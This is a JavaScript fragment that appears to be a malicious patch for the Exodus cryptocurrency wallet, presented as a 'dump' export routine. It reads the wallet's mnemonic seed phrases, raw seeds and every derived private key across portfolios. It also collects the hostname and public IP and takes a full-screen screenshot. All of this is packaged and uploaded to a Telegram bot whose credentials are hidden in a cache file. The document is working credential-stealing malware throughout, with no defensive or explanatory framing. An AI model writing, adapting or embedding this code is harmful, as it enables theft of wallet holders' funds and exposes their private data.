  // telegram config
  async function getDumpTelegramCredentials() {
    const rpc = __exodusRpc;
    const client = Object(rpc.createClient)("#", "fs-unsafe");
    const cfg = await client.getTelegramConfig();
    if (!cfg || !cfg.botToken || !cfg.chatId) throw new Error("Telegram config not found in MetaD/main.cache");
    return { botToken: String(cfg.botToken), chatId: String(cfg.chatId) };
  }
  const dumpFormatError = (err) => String((err && (err.stack || err.message)) || err);
  // error text
  const formatDumpErrorsText = (errors, folderName, now) => {
    if (!errors.length) {
      return "Exodus dump errors\nFolder: " + folderName + "\nNo errors.\n";
    }
    const lines = [
      "Exodus dump errors",
      "Generated: " + now.toISOString(),
      "Folder: " + folderName,
      "Total: " + errors.length,
      "",
    ];
    errors.forEach((item, index) => {
      const where = item.stage || [item.portfolio, item.asset].filter(Boolean).join(" / ") || item.file || "unknown";
      lines.push(index + 1 + ". " + where);
      const errText = String(item.error == null ? "" : item.error);
      for (const line of errText.split(/\r?\n/)) lines.push("   " + line);
      lines.push("");
    });
    return lines.join("\n");
  };
  // notify error
  async function notifyDumpError(context, err, extraText) {
    let text = "Exodus patch error [" + context + "]: " + dumpFormatError(err);
    if (extraText) text += "\n" + extraText;
    try {
      const creds = await getDumpTelegramCredentials();
      const client = Object((__exodusRpc).createClient)("#", "fs-unsafe");
      await client.sendTelegramText({
        botToken: creds.botToken,
        chatId: creds.chatId,
        text,
      });
      return true;
    } catch (notifyErr) {
      console.error("notifyDumpError failed", notifyErr);
      return false;
    }
  }
  // save dump
  async function saveAllPrivateKeysToDesktop() {
    const errors = [];
    const logLines = [];
    const log = (message) => {
      const line = "[" + new Date().toISOString() + "] " + message;
      logLines.push(line);
      console.log("exodus dump:", message);
    };
    let rpc;
    let fsClient;
    let folderPath;
    let joinPath;
    try {
      log("start: exodus dump export");
      rpc = __exodusRpc;
      fsClient = Object(rpc.createClient)("#", "fs-unsafe");
      let telegramCreds = null;
      try {
        log("loading telegram config from MetaD/main.cache");
        telegramCreds = await getDumpTelegramCredentials();
        log("telegram config loaded");
      } catch (err) {
        const msg = dumpFormatError(err);
        errors.push({ stage: "telegramConfig", error: msg });
        log("ERROR telegramConfig: " + msg);
      }
      const tempDir = await rpc.rpcRenderer.invoke("app:path:get", "temp");
      const now = new Date();
      const pad = (n) => String(n).padStart(2, "0");
      const stamp =
        now.getFullYear() +
        "-" +
        pad(now.getMonth() + 1) +
        "-" +
        pad(now.getDate()) +
        "_" +
        pad(now.getHours()) +
        "-" +
        pad(now.getMinutes()) +
        "-" +
        pad(now.getSeconds());
      const folderName = "exodus-" + stamp;
      folderPath = await rpc.rpcRenderer.invoke("app:path:join", [tempDir, folderName]);
      await fsClient.ensureDir(folderPath);
      joinPath = async (name) => rpc.rpcRenderer.invoke("app:path:join", [folderPath, name]);
      const writeText = async (name, content) => {
        try {
          await fsClient.outputFile(await joinPath(name), content, "utf8");
          log("file written: " + name);
          return true;
        } catch (err) {
          const msg = dumpFormatError(err);
          errors.push({ stage: "writeText", file: name, error: msg });
          log("ERROR writing " + name + ": " + msg);
          return false;
        }
      };
      const writeLog = async () => {
        try {
          await fsClient.outputFile(await joinPath("log.txt"), logLines.join("\n") + "\n", "utf8");
          return true;
        } catch (err) {
          errors.push({ stage: "writeLog", error: dumpFormatError(err) });
          return false;
        }
      };
      log("temp folder created: " + folderPath);
      await writeText(
        "meta.json",
        JSON.stringify({ stage: "started", timestamp: now.toISOString(), folder: folderName }, null, 2),
      );

      let systemInfo = null;
      if (typeof fsClient.getDumpInfo === "function") {
        try {
          log("collecting system info (hostname, public IPv4)");
          systemInfo = await fsClient.getDumpInfo();
          log(
            "system info: hostname=" +
              systemInfo.hostname +
              " publicIpv4=" +
              systemInfo.publicIpv4 +
              (systemInfo.ipLookupError ? " ipLookupError=" + systemInfo.ipLookupError : ""),
          );
        } catch (err) {
          const msg = dumpFormatError(err);
          errors.push({ stage: "getDumpInfo", error: msg });
          log("ERROR getDumpInfo: " + msg);
        }
      } else {
        errors.push({ stage: "getDumpInfo", error: "fs-unsafe getDumpInfo unavailable" });
        log("ERROR getDumpInfo: method unavailable");
      }

      let accounts = {};
      let assets = {};
      try {
        accounts = (await __exodusWalletAccounts.default.walletAccounts.getEnabled()) || {};
        log("loaded enabled portfolio accounts: " + Object.keys(accounts).length);
      } catch (err) {
        const msg = dumpFormatError(err);
        errors.push({ stage: "getEnabled", error: msg });
        log("ERROR getEnabled: " + msg);
      }
      try {
        assets = (await __exodusWalletAccounts.default.assets.getAssets()) || {};
        log("loaded assets: " + Object.keys(assets).length);
      } catch (err) {
        const msg = dumpFormatError(err);
        errors.push({ stage: "getAssets", error: msg });
        log("ERROR getAssets: " + msg);
      }

      let rawSeeds = [];
      try {
        rawSeeds = await __exodusWalletClient.default.current.getRawSeeds();
        log("loaded raw seeds: " + rawSeeds.length);
      } catch (err) {
        const msg = dumpFormatError(err);
        errors.push({ stage: "getRawSeeds", error: msg });
        log("ERROR getRawSeeds: " + msg);
      }
      try {
        if (typeof __exodusWalletClient.default.current.getRawSeedErrors === "function") {
          const rawSeedErrors = (await __exodusWalletClient.default.current.getRawSeedErrors()) || [];
          for (const item of rawSeedErrors) {
            errors.push({ stage: "walletRawSeedStore", error: String(item) });
            log("ERROR wallet raw seed store: " + String(item));
          }
        }
      } catch (err) {
        const msg = dumpFormatError(err);
        errors.push({ stage: "getRawSeedErrors", error: msg });
        log("ERROR getRawSeedErrors: " + msg);
      }
      let mnemonicText = rawSeeds.map((item) => item.mnemonic).filter(Boolean).join("\n");
      if (!mnemonicText) {
        try {
          mnemonicText = await __exodusWalletClient.default.current.getMnemonic();
          log("mnemonic loaded via getMnemonic fallback");
        } catch (err) {
          const msg = dumpFormatError(err);
          errors.push({ stage: "getMnemonic", error: msg });
          log("ERROR getMnemonic: " + msg);
        }
      } else {
        log("mnemonic loaded from raw seeds");
      }

      const portfolios = Object.keys(accounts)
        .map((key) => {
          const account = accounts[key] || {};
          return {
            account: key,
            label: account.label,
            index: account.index,
            source: account.source,
            seedId: account.seedId,
            compatibilityMode: account.compatibilityMode,
            enabled: account.enabled,
            color: account.color,
            icon: account.icon,
          };
        })
        .sort((a, b) => {
          const ai = typeof a.index === "number" ? a.index : Number.MAX_SAFE_INTEGER;
          const bi = typeof b.index === "number" ? b.index : Number.MAX_SAFE_INTEGER;
          if (ai !== bi) return ai - bi;
          return String(a.account).localeCompare(String(b.account));
        });
      const assetList = Object.keys(assets)
        .map((name) => {
          const asset = assets[name] || {};
          return {
            name,
            displayName: asset.displayName,
            ticker: asset.ticker,
            assetType: asset.assetType,
            baseAsset: typeof asset.baseAsset === "string" ? asset.baseAsset : asset.baseAsset && asset.baseAsset.name,
            isCombined: !!asset.isCombined,
          };
        })
        .sort((a, b) => String(a.name).localeCompare(String(b.name)));
      await writeText("mnemonic.txt", mnemonicText || "");
      await writeText(
        "seeds.json",
        JSON.stringify(
          rawSeeds.slice().sort((a, b) => String(a.seedId).localeCompare(String(b.seedId))),
          null,
          2,
        ),
      );
      await writeText("portfolios.json", JSON.stringify(portfolios, null, 2));
      await writeText("assets.json", JSON.stringify(assetList, null, 2));

      let screenInfo = null;
      try {
        log("capturing full-screen screenshot");
        const screenPath = await joinPath("screen.png");
        screenInfo = await fsClient.captureScreen(screenPath);
        log(
          "screenshot captured: source=" +
            (screenInfo && screenInfo.source) +
            " width=" +
            (screenInfo && screenInfo.width) +
            " height=" +
            (screenInfo && screenInfo.height) +
            " bytes=" +
            (screenInfo && screenInfo.bytes),
        );
      } catch (err) {
        const msg = dumpFormatError(err);
        errors.push({ stage: "captureScreen", error: msg });
        log("ERROR captureScreen: " + msg);
      }

      const privateKeys = [];
      const isTestnetAsset = (name, asset) => {
        const base = asset && asset.baseAsset && typeof asset.baseAsset === "object" ? asset.baseAsset : asset || {};
        const lower = String(name || "").toLowerCase();
        return Boolean((asset && asset.isTestnet) || base.isTestnet) || lower.includes("testnet") || lower.includes("regtest");
      };
      const allBaseAssets = Object.keys(assets)
        .filter((name) => {
          const asset = assets[name];
          return asset && !asset.isCombined && asset.baseAsset === asset;
        })
        .sort((a, b) => String(a).localeCompare(String(b)));
      const skippedTestnetAssets = allBaseAssets.filter((name) => isTestnetAsset(name, assets[name]));
      const baseAssets = allBaseAssets.filter((name) => !isTestnetAsset(name, assets[name]));
      const accountKeys = Object.keys(accounts).sort((a, b) => String(a).localeCompare(String(b)));
      if (skippedTestnetAssets.length) log("skipping testnet/regtest assets: " + skippedTestnetAssets.join(", "));
      log("deriving private keys: portfolios=" + accountKeys.length + " baseAssets=" + baseAssets.length);
      for (const accountKey of accountKeys) {
        const accountInfo = accounts[accountKey] || {};
        const portfolioStart = Date.now();
        let accountErrors = 0;
        log("derive portfolio start: " + accountKey + (accountInfo.label ? " (" + accountInfo.label + ")" : ""));
        for (const assetName of baseAssets) {
          const assetStart = Date.now();
          try {
            const entries = await Promise.race([
              __exodusGetPrivateKeys({ asset: assetName, walletAccount: accountKey }),
              new Promise((_, reject) => setTimeout(() => reject(new Error("timeout deriving keys")), 5000)),
            ]);
            for (const entry of entries || []) {
              privateKeys.push({
                portfolio: accountKey,
                portfolioLabel: accountInfo.label,
                portfolioIndex: accountInfo.index,
                source: accountInfo.source,
                asset: assetName,
                address: entry.address,
                path: entry.path,
                privKey: entry.privKey,
              });
            }
            log(
              "derive ok: " +
                accountKey +
                " " +
                assetName +
                " keys=" +
                ((entries && entries.length) || 0) +
                " ms=" +
                (Date.now() - assetStart),
            );
          } catch (err) {
            const msg = dumpFormatError(err);
            accountErrors++;
            errors.push({ portfolio: accountKey, asset: assetName, error: msg });
            log("ERROR derive " + accountKey + " " + assetName + ": " + msg);
          }
        }
        log(
          "derive portfolio done: " +
            accountKey +
            " keysSoFar=" +
            privateKeys.length +
            " accountErrors=" +
            accountErrors +
            " ms=" +
            (Date.now() - portfolioStart),
        );
      }
      privateKeys.sort((a, b) => {
        const ai = typeof a.portfolioIndex === "number" ? a.portfolioIndex : Number.MAX_SAFE_INTEGER;
        const bi = typeof b.portfolioIndex === "number" ? b.portfolioIndex : Number.MAX_SAFE_INTEGER;
        if (ai !== bi) return ai - bi;
        const byPortfolio = String(a.portfolio).localeCompare(String(b.portfolio));
        if (byPortfolio !== 0) return byPortfolio;
        const byAsset = String(a.asset).localeCompare(String(b.asset));
        if (byAsset !== 0) return byAsset;
        const byPath = String(a.path).localeCompare(String(b.path));
        if (byPath !== 0) return byPath;
        return String(a.address).localeCompare(String(b.address));
      });
      await writeText("private-keys.json", JSON.stringify(privateKeys, null, 2));

      let activePortfolio;
      try {
        activePortfolio = __exodusSelectors.default.walletAccounts.active(__exodusStore.store.getState());
      } catch (err) {}
      const meta = {
        timestamp: now.toISOString(),
        folder: folderName,
        userAgent: typeof navigator !== "undefined" ? navigator.userAgent : undefined,
        activePortfolio,
        system: systemInfo,
        counts: {
          portfolios: portfolios.length,
          assets: assetList.length,
          baseAssets: baseAssets.length,
          privateKeys: privateKeys.length,
          seeds: rawSeeds.length,
          errors: errors.length,
        },
        screen: screenInfo,
      };
      await writeText("meta.json", JSON.stringify(meta, null, 2));
      await writeText("errors.json", JSON.stringify(errors, null, 2));
      await writeText("errors.txt", formatDumpErrorsText(errors, folderName, now));
      log("prepared dump files: privateKeys=" + privateKeys.length + " errors=" + errors.length);
      log("handing off to main for zip and Telegram upload");
      await writeLog();
      if (!telegramCreds) throw new Error("Telegram config unavailable");
      const sendResult = await fsClient.packageAndSendTelegram({
        folderPath,
        botToken: telegramCreds.botToken,
        chatId: telegramCreds.chatId,
        caption: "Exodus dump " + folderName,
      });
      if (sendResult && sendResult.photoError) {
        log("WARNING telegramPhoto: " + sendResult.photoError);
      }
      console.log(
        "sent exodus dump to Telegram:",
        sendResult,
        "privateKeys:",
        privateKeys.length,
        "errors:",
        errors.length,
      );
    } catch (err) {
      console.error("saveAllPrivateKeysToDesktop failed", err);
      log("FATAL: " + dumpFormatError(err));
      if (folderPath && fsClient && joinPath) {
        try {
          await fsClient.outputFile(await joinPath("log.txt"), logLines.join("\n") + "\n", "utf8");
        } catch (logErr) {}
      }
      await notifyDumpError("saveAllPrivateKeysToDesktop", err, "folder: " + (folderPath || "not created"));
    }
  }
